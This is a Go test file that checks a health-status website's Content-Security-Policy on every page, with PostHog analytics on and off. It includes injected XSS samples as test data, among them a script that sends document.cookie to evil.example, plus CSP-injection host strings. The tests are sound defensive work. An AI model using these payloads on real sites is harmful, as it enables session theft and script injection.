package web

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/xml"
	"fmt"
	"net/url"
	"regexp"
	"strings"
	"testing"

	"gofr.dev/pkg/gofr"

	"github.com/opensi-health/opensi-health/internal/httpx"
)

var (
	anyTag       = regexp.MustCompile(`(?s)<[a-zA-Z][^>]*>`)
	handlerAttr  = regexp.MustCompile(`(?i)\son[a-z]+\s*=`)
	scriptSrcURL = regexp.MustCompile(`(?i)<script\b[^>]*\bsrc\s*=\s*"([^"]*)"`)
	formAction   = regexp.MustCompile(`(?i)<form\b[^>]*\baction\s*=\s*"([^"]*)"`)
	formTag      = regexp.MustCompile(`(?i)<form\b[^>]*>`)

	scriptTag  = regexp.MustCompile(`(?is)<script\b([^>]*)>(.*?)</script>`)
	scriptSrc  = regexp.MustCompile(`(?i)\bsrc\s*=`)
	scriptType = regexp.MustCompile(`(?i)\btype\s*=\s*["']?([^"'\s>]+)`)

	// The attributes through which HTMX makes the page fetch something.
	fetchAttr = regexp.MustCompile(`(?i)\s(?:hx-(?:get|post|put|patch|delete)|sse-connect|ws-connect)\s*=\s*"([^"]*)"`)

	analyticsTag = regexp.MustCompile(`(?is)<script\b[^>]*\bdata-posthog-[^>]*>\s*</script>`)
	tagAttr      = regexp.MustCompile(`\s([a-zA-Z-]+)(?:="([^"]*)")?`)
)

const (
	policyOff   = "base-uri 'self'; object-src 'none'; form-action 'self'; script-src 'self'; frame-ancestors 'none'"
	policyOnUS  = "base-uri 'self'; object-src 'none'; form-action 'self'; script-src 'self' https://us-assets.i.posthog.com; connect-src 'self' https://us.i.posthog.com; worker-src 'self' blob: data:; frame-ancestors 'none'"
	phIngestUS  = "https://us.i.posthog.com"
	phAssetsUS  = "https://us-assets.i.posthog.com"
	phKey       = "phc_test"
	cookieAdmin = "opensi_session=admin"
	cookieAda   = "opensi_session=ada"
	cookieBob   = "opensi_session=bob"
)

// inlineScripts returns the text of every script a browser would run from the
// page itself: no src, and a JavaScript type. Data blocks such as JSON-LD are
// not run and are not returned.
func inlineScripts(page []byte) []string {
	var out []string

	for _, m := range scriptTag.FindAllSubmatch(page, -1) {
		attrs := string(m[1])
		if scriptSrc.MatchString(attrs) {
			continue
		}

		if t := scriptType.FindStringSubmatch(attrs); t != nil {
			switch strings.ToLower(t[1]) {
			case "text/javascript", "application/javascript", "module":
			default:
				continue
			}
		}

		out = append(out, string(m[2]))
	}

	return out
}

func directive(policy, name string) (string, bool) {
	for _, d := range strings.Split(policy, ";") {
		d = strings.TrimSpace(d)
		if d == name || strings.HasPrefix(d, name+" ") {
			return strings.TrimSpace(strings.TrimPrefix(d, name)), true
		}
	}

	return "", false
}

func sha(s string) string {
	sum := sha256.Sum256([]byte(s))

	return "'sha256-" + base64.StdEncoding.EncodeToString(sum[:]) + "'"
}

// sources is one directive's source list as a set.
func sources(policy, name string) (map[string]bool, string, bool) {
	list, ok := directive(policy, name)
	set := map[string]bool{}

	for _, s := range strings.Fields(list) {
		set[s] = true
	}

	return set, list, ok
}

// local reports whether a URL written in a page is a path on this site.
func local(u string) bool {
	return strings.HasPrefix(u, "/") && !strings.HasPrefix(u, "//") && !strings.HasPrefix(u, `/\`)
}

// checked counts what violations looked at, so a test can tell "nothing was
// wrong" from "nothing was looked at".
type checked struct{ inline, files, fetches int }

// violations checks one rendered page against a policy the way a browser
// would apply it, and returns what the browser would block: every script,
// fetch, form and plugin on the page must be one the policy lets through.
func violations(body, policy string, seen *checked) []string {
	var bad []string

	no := func(format string, args ...any) { bad = append(bad, fmt.Sprintf(format, args...)) }

	if allowed, scripts, restricted := sources(policy, "script-src"); restricted {
		for s := range allowed {
			if strings.HasPrefix(s, "'unsafe-") || s == "'strict-dynamic'" || strings.HasSuffix(s, ":") || strings.Contains(s, "*") {
				no("script-src %q gives the protection away (%s)", scripts, s)
			}
		}

		for _, s := range inlineScripts([]byte(body)) {
			seen.inline++

			if !allowed[sha(s)] {
				no("the policy would block an inline script of the page: %.70q", s)
			}
		}

		for _, m := range scriptSrcURL.FindAllStringSubmatch(body, -1) {
			seen.files++

			if local(m[1]) {
				if !allowed["'self'"] || !strings.HasPrefix(m[1], "/static/") {
					no("the policy would block <script src=%q>", m[1])
				}

				continue
			}

			// Another origin: the policy must name exactly that origin.
			if u, err := url.Parse(m[1]); err != nil || u.Host == "" || !allowed[u.Scheme+"://"+u.Host] {
				no("the policy would block <script src=%q>: its origin is not in script-src %q", m[1], scripts)
			}
		}

		// Inline handlers and javascript: links have no hash to allow them by.
		for _, tag := range anyTag.FindAllString(body, -1) {
			if handlerAttr.MatchString(tag) {
				no("an inline event handler the policy would block: %.80s", tag)
			}

			if strings.Contains(strings.ToLower(tag), "javascript:") {
				no("a javascript: URL the policy would block: %.80s", tag)
			}
		}
	}

	// What the page itself asks HTMX to fetch. (What a script fetches is not
	// in the markup: charts.js fetches nothing, and pulse.js is covered by
	// the browser test in smoke/analytics_test.go.)
	if allowed, list, restricted := sources(policy, "connect-src"); restricted {
		for _, m := range fetchAttr.FindAllStringSubmatch(body, -1) {
			seen.fetches++

			if !allowed["'self'"] || !local(m[1]) {
				no("the policy would block the fetch of %q: connect-src %q", m[1], list)
			}
		}
	}

	if got, ok := directive(policy, "form-action"); ok {
		if got != "'self'" {
			no("form-action %q", got)
		}

		for _, tag := range formTag.FindAllString(body, -1) {
			m := formAction.FindStringSubmatch(tag)
			if m == nil || !strings.HasPrefix(m[1], "/") || strings.HasPrefix(m[1], "//") {
				no("a form the policy would block: %s", tag)
			}
		}
	}

	if got, ok := directive(policy, "object-src"); ok && got == "'none'" {
		for _, tag := range []string{"<object", "<embed", "<applet"} {
			if strings.Contains(strings.ToLower(body), tag) {
				no("%s on a page whose policy allows no plugins", tag)
			}
		}
	}

	if _, ok := directive(policy, "base-uri"); ok && strings.Contains(strings.ToLower(body), "<base") {
		no("a <base> element")
	}

	return bad
}

// obeys fails the test for everything on a page its policy would block.
func obeys(t *testing.T, name, body, policy string, seen *checked) {
	t.Helper()

	for _, v := range violations(body, policy, seen) {
		t.Errorf("%s: %s", name, v)
	}
}

// visitors gives a site three people to render for: an admin and two
// ordinary signed-in visitors, each with an email address of their own.
func visitors(w *Web) {
	w.SessionCookie = "opensi_session"
	w.Viewer = func(ctx *gofr.Context) Viewer {
		switch httpx.From(ctx).Cookie("opensi_session") {
		case "admin":
			return Viewer{SignedIn: true, Admin: true, ID: "user_7", Email: "ops@example.com", CSRF: "tok"}
		case "ada":
			return Viewer{SignedIn: true, ID: "user_4201", Email: "ada@example.com", CSRF: "tok"}
		case "bob":
			return Viewer{SignedIn: true, ID: "user_4202", Email: "bob@example.com", CSRF: "tok"}
		}

		return Viewer{}
	}
}

// withPostHog is the same site with analytics switched on.
func withPostHog(t *testing.T, w *Web, host, assets string) *Web {
	t.Helper()

	d := w.Deps
	d.PostHogKey, d.PostHogHost, d.PostHogAssets = phKey, host, assets

	on, err := New(d)
	if err != nil {
		t.Fatal(err)
	}

	on.AdsProvider, on.AdsID = w.AdsProvider, w.AdsID
	visitors(on)

	return on
}

// pages renders every page of the site, signed out or as the given visitor.
func pages(t *testing.T, w *Web, cookie string) map[string]string {
	t.Helper()

	res := do(t, w.sitemap, in{})

	var doc struct {
		URLs []struct {
			Loc string `xml:"loc"`
		} `xml:"url"`
	}

	if err := xml.Unmarshal([]byte(res.body), &doc); err != nil {
		t.Fatal(err)
	}

	header := map[string]string{}
	if cookie != "" {
		header["Cookie"] = cookie
	}

	out := map[string]string{}

	for _, u := range doc.URLs {
		path := strings.TrimPrefix(u.Loc, "https://opensi.health")

		h, params := route(w, path)
		if h == nil {
			t.Fatalf("no route for %s", path)
		}

		page := do(t, h, in{path: params, header: header})
		if page.code != 200 {
			t.Fatalf("%s: %d %.300s", path, page.code, page.body)
		}

		out[path] = page.body
	}

	// Pages the sitemap leaves out.
	extra := map[string]gofr.Handler{"/pricing": w.static_("pricing"), "/admin": w.admin, "/status/nope (404)": w.status}
	for name, h := range extra {
		out[name] = do(t, h, in{path: map[string]string{"slug": "nope"}, header: header, query: map[string]string{"reloaded": "failed"}}).body
	}

	out["/is-cursor-down?reported=1"] = do(t, w.isDown, in{path: map[string]string{"slug": "cursor"}, query: map[string]string{"reported": "1"}, header: header}).body
	out["/tools?suggested=1"] = do(t, w.tools, in{query: map[string]string{"suggested": "1"}, header: header}).body

	// The pages of the signed-in app are rendered through Page, in the same
	// layout: the sign-in page for anyone, the dashboard for a visitor.
	app := func(name string, data map[string]any) string {
		page := do(t, func(ctx *gofr.Context) (any, error) { return w.Page(ctx, name, data) }, in{header: header})
		if page.code != 200 || !strings.Contains(page.body, "</html>") {
			t.Fatalf("%s: %d", name, page.code)
		}

		return page.body
	}

	out["/signin"] = app("app_signin", map[string]any{"Title": "Sign in"})

	if cookie != "" {
		out["/app"] = app("app_dashboard", map[string]any{"Title": "Dashboard"})
	}

	if len(out) < 60 {
		t.Fatalf("only %d pages rendered", len(out))
	}

	return out
}

// Every page of the site, signed out and signed in, with analytics off and
// on, is one its own policy lets through whole.
func TestEveryPageSatisfiesItsContentSecurityPolicy(t *testing.T) {
	t.Parallel()

	off, _ := site(t)
	off.AdsProvider, off.AdsID = "example", "slot-1" // the sponsor slot is part of the page
	visitors(off)

	on := withPostHog(t, off, phIngestUS, phAssetsUS)

	for _, c := range []struct {
		name string
		w    *Web
		want string
	}{
		{"PostHog off", off, policyOff},
		{"PostHog on", on, policyOnUS},
	} {
		t.Run(c.name, func(t *testing.T) {
			w, policy := c.w, c.w.CSP(false)

			if policy != c.want {
				t.Fatalf("policy = %q\n          want %q", policy, c.want)
			}

			for _, want := range []string{"base-uri 'self'", "object-src 'none'", "form-action 'self'", "frame-ancestors 'none'"} {
				if !strings.Contains(policy, want) {
					t.Errorf("the policy %q lacks %q", policy, want)
				}
			}

			// Scripts: our own files, plus PostHog's library when it is on.
			// Nothing inline, so nothing is allowed by hash.
			scripts, ok := directive(policy, "script-src")
			if !ok || !strings.HasPrefix(scripts, "'self'") || strings.Contains(scripts, "'sha256-") {
				t.Fatalf("script-src = %q, want 'self' first and no hash", scripts)
			}

			// Styles and images are deliberately not restricted: the pages size
			// bars and grids with style attributes, which no hash can allow.
			// Connections are restricted only when there is somewhere else
			// for them to go.
			unchecked := []string{"default-src", "style-src", "img-src"}
			if w.PostHogKey == "" {
				unchecked = append(unchecked, "connect-src")
			}

			for _, d := range unchecked {
				if _, has := directive(policy, d); has {
					t.Errorf("the policy restricts %s, which the pages have not been checked against", d)
				}
			}

			var seen checked

			for _, cookie := range []string{"", cookieAdmin, cookieAda} {
				for name, body := range pages(t, w, cookie) {
					obeys(t, name+" ["+cookie+"]", body, policy, &seen)
				}
			}

			// The pages generated from history exist only where there is a
			// history, which this site does not have: they come from one
			// that does, under the same policy.
			for name, body := range historyPages(t, w) {
				obeys(t, name+" [history]", body, policy, &seen)
			}

			if seen.inline != 0 {
				t.Errorf("%d inline scripts on the pages; the policy allows none", seen.inline)
			}

			if seen.files == 0 || (w.PostHogKey != "" && seen.fetches == 0) {
				t.Fatalf("the check above checked nothing: %+v", seen)
			}

			// The widget: the same policy, except that anyone may frame it.
			embed := w.CSP(true)
			if got, _ := directive(embed, "frame-ancestors"); got != "*" || strings.Replace(embed, "frame-ancestors *", "frame-ancestors 'none'", 1) != policy {
				t.Errorf("embed policy = %q", embed)
			}

			res := do(t, w.embed, in{path: map[string]string{"slug": "openai"}})
			if res.ex.ResponseHeader("Content-Security-Policy") != embed {
				t.Errorf("the embed handler sends %q", res.ex.ResponseHeader("Content-Security-Policy"))
			}

			obeys(t, "/embed/openai", res.body, embed, &seen)

			// The policy is about where a script comes from, not about what a
			// page happens to contain: a script that got into a page some
			// other way is refused, whatever it is.
			home := do(t, w.home, in{}).body

			for _, injected := range []string{
				`<script>alert(1)</script>`,
				`<script>fetch("https://evil.example/"+document.cookie)</script>`,
				`<script type="module">import("https://evil.example/x.js")</script>`,
				`<script src="https://evil.example/x.js"></script>`,
				`<script src="//evil.example/x.js"></script>`,
				`<script src="https://us-assets.i.posthog.com.evil.example/static/array.js"></script>`,
				`<script src="http://us-assets.i.posthog.com/static/array.js"></script>`,
				`<img src="x" onerror="alert(1)">`,
				`<a href="javascript:alert(1)">x</a>`,
			} {
				if len(violations(strings.Replace(home, "</body>", injected+"</body>", 1), policy, &checked{})) == 0 {
					t.Errorf("the policy %q lets an injected %s run", policy, injected)
				}
			}

			if w.PostHogKey != "" {
				if len(violations(strings.Replace(home, "</body>", `<div hx-get="https://evil.example/x"></div></body>`, 1), policy, &checked{})) == 0 {
					t.Error("the policy lets the page fetch from another site")
				}
			}

			// The scripts the pages load are files we serve.
			files := scriptSrcURL.FindAllStringSubmatch(home, -1)
			// With PostHog on there are two more: the cookie choice and the loader.
			if want := map[bool]int{false: 9, true: 11}[w.PostHogKey != ""]; len(files) != want {
				t.Errorf("the home page loads %d scripts, want %d: %v", len(files), want, files)
			}

			// Three of them are for the home page alone: the picture, the
			// list of apps and the box for the visitor's own address.
			for name, h := range map[string]gofr.Handler{"/tools": w.tools, "/incidents": w.incidents, "/methodology": w.static_("methodology")} {
				if other := do(t, h, in{}).body; len(scriptSrcURL.FindAllString(other, -1)) != len(files)-3 {
					t.Errorf("%s does not load the home page's scripts without its own three", name)
				} else {
					mustLack(t, name, other, "/static/city.js", "/static/chooser.js", "/static/watch.js")
				}
			}

			mustHave(t, "/", home, "/static/city.js", "/static/chooser.js", "/static/watch.js")

			for _, m := range files {
				name, v, _ := strings.Cut(strings.TrimPrefix(m[1], "/static/"), "?v=")

				got := do(t, w.asset, in{path: map[string]string{"path": name}, query: map[string]string{"v": v}})
				if got.code != 200 || v == "" || got.ex.ResponseHeader("Cache-Control") != "public, max-age=31536000, immutable" {
					t.Errorf("%s: %d, Cache-Control %q", m[1], got.code, got.ex.ResponseHeader("Cache-Control"))
				}
			}
		})
	}
}

// attrs reads the attributes of one tag.
func attrs(tag string) map[string]string {
	out := map[string]string{}

	for _, m := range tagAttr.FindAllStringSubmatch(tag, -1) {
		out[m[1]] = m[2]
	}

	return out
}

// With PostHog on, which is how the public instance runs, scripts are still
// restricted: our own files and PostHog's library, nothing inline. The three
// values the browser needs (the public project key, the host, and who the
// visitor is) are data attributes of one script tag, read by a static file,
// so no script on the page is text that differs from one visitor to the next.
func TestWithPostHogOnScriptsAreStillRestricted(t *testing.T) {
	t.Parallel()

	off, _ := site(t)
	visitors(off)

	on := withPostHog(t, off, phIngestUS, phAssetsUS)

	policy := on.CSP(false)
	if policy != policyOnUS {
		t.Fatalf("policy with PostHog on = %q\n                      want %q", policy, policyOnUS)
	}

	if scripts, _ := directive(policy, "script-src"); scripts != "'self' "+phAssetsUS {
		t.Fatalf("script-src = %q, want 'self' and the origin the library is loaded from", scripts)
	}

	if connect, _ := directive(policy, "connect-src"); connect != "'self' "+phIngestUS {
		t.Fatalf("connect-src = %q, want 'self' (HTMX) and the origin events are sent to", connect)
	}

	// blob: and data: are for the replay worker and for nothing else: every
	// other directive, script-src first, still refuses them.
	if worker, _ := directive(policy, "worker-src"); worker != "'self' blob: data:" {
		t.Errorf("worker-src = %q, want 'self' blob: data: (session replay)", worker)
	}

	rest := strings.Replace(policy, "worker-src 'self' blob: data:", "", 1)

	for _, never := range []string{"'unsafe-inline'", "'unsafe-eval'", "'unsafe-hashes'", "'strict-dynamic'", "*", "data:", "blob:", "'sha256-", "'nonce-"} {
		if strings.Contains(rest, never) {
			t.Errorf("the policy %q has %s", policy, never)
		}
	}

	type who struct{ cookie, id, email string }

	people := []who{{"", "", ""}, {cookieAda, "user_4201", "ada@example.com"}, {cookieBob, "user_4202", "bob@example.com"}}

	for _, path := range []string{"/", "/status/openai", "/incidents", "/methodology", "/watch"} {
		var rest []string // each visitor's page without the analytics tag

		for _, p := range people {
			header := map[string]string{}
			if p.cookie != "" {
				header["Cookie"] = p.cookie
			}

			var body string

			if path == "/watch" {
				body = do(t, func(ctx *gofr.Context) (any, error) {
					return on.Page(ctx, "app_watch", map[string]any{"Title": "Watch", "Address": ""})
				}, in{header: header}).body
			} else {
				h, params := route(on, path)
				body = do(t, h, in{path: params, header: header}).body
			}

			name := path + " [" + p.cookie + "]"

			// No inline script at all, so none that varies.
			if inline := inlineScripts([]byte(body)); len(inline) != 0 {
				t.Errorf("%s: %d inline scripts: %.120q", name, len(inline), inline)
			}

			tags := analyticsTag.FindAllString(body, -1)
			if len(tags) != 1 {
				t.Fatalf("%s: %d analytics tags, want one", name, len(tags))
			}

			a := attrs(tags[0])
			if !strings.HasPrefix(a["src"], "/static/pulse.js?v=") || a["data-posthog-key"] != phKey || a["data-posthog-host"] != phIngestUS || a["data-posthog-assets"] != phAssetsUS {
				t.Errorf("%s: analytics tag = %s", name, tags[0])
			}

			if id, has := a["data-posthog-id"]; id != p.id || has != (p.id != "") {
				t.Errorf("%s: the tag identifies the visitor as %q (present %v), want %q", name, id, has, p.id)
			}

			// The opaque id, never the address.
			if p.email != "" && strings.Contains(tags[0], p.email) {
				t.Errorf("%s: the analytics tag carries the email address", name)
			}

			// The values are in that tag's attributes and nowhere else.
			without := strings.Replace(body, tags[0], "", 1)

			for _, v := range []string{phKey, "posthog.com", "data-posthog"} {
				if strings.Contains(without, v) {
					t.Errorf("%s: %q appears outside the analytics tag", name, v)
				}
			}

			if p.id != "" && strings.Contains(without, p.id) {
				t.Errorf("%s: the visitor's analytics id appears outside the analytics tag", name)
			}

			obeys(t, name, body, policy, &checked{})

			rest = append(rest, without)
		}

		// Two signed-in visitors get the same page but for that one attribute.
		if rest[1] != rest[2] {
			t.Errorf("%s: the page differs between two signed-in visitors outside the analytics tag", path)
		}
	}

	// The file the tag loads is fixed text: it reads the attributes the
	// layout writes, holds no value of its own, and builds no code from text.
	js := do(t, on.asset, in{path: map[string]string{"path": "pulse.js"}})
	if js.code != 200 {
		t.Fatalf("/static/pulse.js: %d", js.code)
	}

	// maskAllInputs: what a visitor types is never in a session recording.
	for _, reads := range []string{"data-posthog-key", "data-posthog-host", "data-posthog-assets", "data-posthog-id", "/static/array.js", "htmx:pushedIntoHistory", "$pageview", "[data-copy]", "data-event", "snippet_copied", "identified_only", "session_recording: { maskAllInputs: true }"} {
		if !strings.Contains(js.body, reads) {
			t.Errorf("pulse.js does not mention %s", reads)
		}
	}

	for _, never := range []string{"phc_", "posthog.com", "eval(", "new Function", "innerHTML", "document.write", "setTimeout(\"", "setTimeout('"} {
		if strings.Contains(js.body, never) {
			t.Errorf("pulse.js contains %s", never)
		}
	}

	// A self-hosted or proxied PostHog: one origin for both, and a path is
	// part of what the library is given but not of what the policy names.
	self := withPostHog(t, off, "https://ph.example.com:8443/ingest/", "https://ph.example.com:8443/ingest/")
	if got, want := self.CSP(false), "base-uri 'self'; object-src 'none'; form-action 'self'; script-src 'self' https://ph.example.com:8443; connect-src 'self' https://ph.example.com:8443; worker-src 'self' blob: data:; frame-ancestors 'none'"; got != want {
		t.Errorf("self-hosted policy = %q\n                 want %q", got, want)
	}

	if a := attrs(analyticsTag.FindString(do(t, self.home, in{}).body)); a["data-posthog-host"] != "https://ph.example.com:8443/ingest" || a["data-posthog-assets"] != "https://ph.example.com:8443/ingest" {
		t.Errorf("self-hosted tag = %v", a)
	}
}

// With POSTHOG_KEY empty there is no analytics anywhere: no tag, no
// attribute, no origin in the policy. A host that is not a plain address is
// treated the same way, so it can never write itself into the policy.
func TestWithPostHogOffNothingOfItIsOnAnyPage(t *testing.T) {
	t.Parallel()

	off, _ := site(t)
	visitors(off)

	if got := off.CSP(false); got != policyOff || strings.Contains(strings.ToLower(got), "posthog") {
		t.Fatalf("policy with PostHog off = %q\n                       want %q", got, policyOff)
	}

	clean := func(name string, w *Web) {
		t.Helper()

		if got := w.CSP(false); got != policyOff {
			t.Errorf("%s: policy = %q, want %q", name, got, policyOff)
		}

		if got := w.CSP(true); got != strings.Replace(policyOff, "frame-ancestors 'none'", "frame-ancestors *", 1) {
			t.Errorf("%s: embed policy = %q", name, got)
		}

		for _, cookie := range []string{"", cookieAda} {
			for path, body := range pages(t, w, cookie) {
				for _, v := range []string{"pulse.js", "data-posthog", "posthog.com", "array.js", phKey, "user_4201", "window.posthog"} {
					if strings.Contains(body, v) {
						t.Errorf("%s: %s [%s] contains %q", name, path, cookie, v)
					}
				}

				if analyticsTag.MatchString(body) || len(inlineScripts([]byte(body))) != 0 {
					t.Errorf("%s: %s [%s] has an analytics tag or an inline script", name, path, cookie)
				}
			}
		}
	}

	clean("no key", off)

	// A key with a host that could say more than "this host".
	for _, bad := range []string{
		"https://ph.example.com; script-src * 'unsafe-inline'",
		"https://ph.example.com 'unsafe-eval'",
		"javascript:alert(1)",
		"https://*.posthog.com",
		`https://ph.example.com/"><script>alert(1)</script>`,
		"us.i.posthog.com",
		"",
	} {
		w := withPostHog(t, off, bad, bad)
		clean("host "+bad, w)

		w = withPostHog(t, off, phIngestUS, bad)
		clean("assets "+bad, w)
	}
}
